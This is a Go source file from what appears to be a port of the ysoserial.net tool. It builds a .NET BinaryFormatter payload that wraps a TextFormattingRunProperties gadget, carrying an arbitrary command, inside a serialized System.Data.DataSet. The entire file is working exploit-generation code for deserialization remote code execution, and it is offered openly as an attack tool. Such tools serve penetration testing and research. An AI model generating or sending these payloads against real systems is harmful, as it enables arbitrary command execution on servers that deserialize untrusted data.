package gadgetchains

import (
	"github.com/esonhugh/ysoysoserial.net/dotnet/assemblies"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type DataSet struct {
	*types.SerializedStream
}

func (g *DataSet) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *DataSet) Generate(cmd string) (ISerializedStream, error) {
	tfrp := &TextFormattingRunProperties{}
	innerStream, err := tfrp.Generate(cmd)
	if err != nil {
		return nil, err
	}
	innerBytes := innerStream.GetStream().ToBytes()

	systemData := assemblies.Versions["4.0.0.0"]["System.Data"]
	stream := types.NewSerializedStream()

	library := &types.BinaryLibrary{
		LibraryId:   2,
		LibraryName: systemData.String(),
	}

	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(library)
	stream.AddRecord(&types.ClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId: 1,
			Name:  "System.Data.DataSet",
			MemberNames: []string{
				"DataSet.RemotingFormat", "DataSet.DataSetName", "DataSet.Namespace", "DataSet.Prefix",
				"DataSet.CaseSensitive", "DataSet.LocaleLCID", "DataSet.EnforceConstraints", "DataSet.ExtendedProperties",
				"DataSet.Tables.Count", "DataSet.Tables_0",
			},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.Class, enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.Primitive, enums.Primitive, enums.Primitive, enums.Object, enums.Primitive, enums.PrimitiveArray},
			AdditionalInfos: []interface{}{
				&types.ClassTypeInfo{TypeName: "System.Data.SerializationFormat", LibraryId: library.LibraryId},
				enums.Boolean,
				enums.Int32,
				enums.Boolean,
				enums.Int32,
				enums.Byte,
			},
		},
		LibraryId: library.LibraryId,
		MemberValues: []interface{}{
			&types.ClassWithMembersAndTypes{
				ClassInfo: &types.ClassInfo{
					ObjId:       -3,
					Name:        "System.Data.SerializationFormat",
					MemberNames: []string{"value__"},
				},
				MemberTypeInfo: &types.MemberTypeInfo{
					BinaryTypeEnums: []enums.BinaryTypeEnum{enums.Primitive},
					AdditionalInfos: []interface{}{enums.Int32},
				},
				LibraryId:    library.LibraryId,
				MemberValues: []interface{}{int32(1)},
			},
			&types.BinaryObjectString{ObjId: 4},
			&types.MemberReference{IdRef: 4},
			&types.MemberReference{IdRef: 4},
			false,
			int32(1033),
			false,
			&types.ObjectNull{},
			int32(1),
			&types.MemberReference{IdRef: 5},
		},
	})
	stream.AddRecord(&types.ArraySinglePrimitive{
		ArrayInfo:         &types.ArrayInfo{ObjId: 5, MemberCount: int32(len(innerBytes))},
		PrimitiveTypeEnum: enums.Byte,
		Members:           innerBytes,
	})
	stream.AddRecord(&types.MessageEnd{})

	return &DataSet{stream}, nil
}
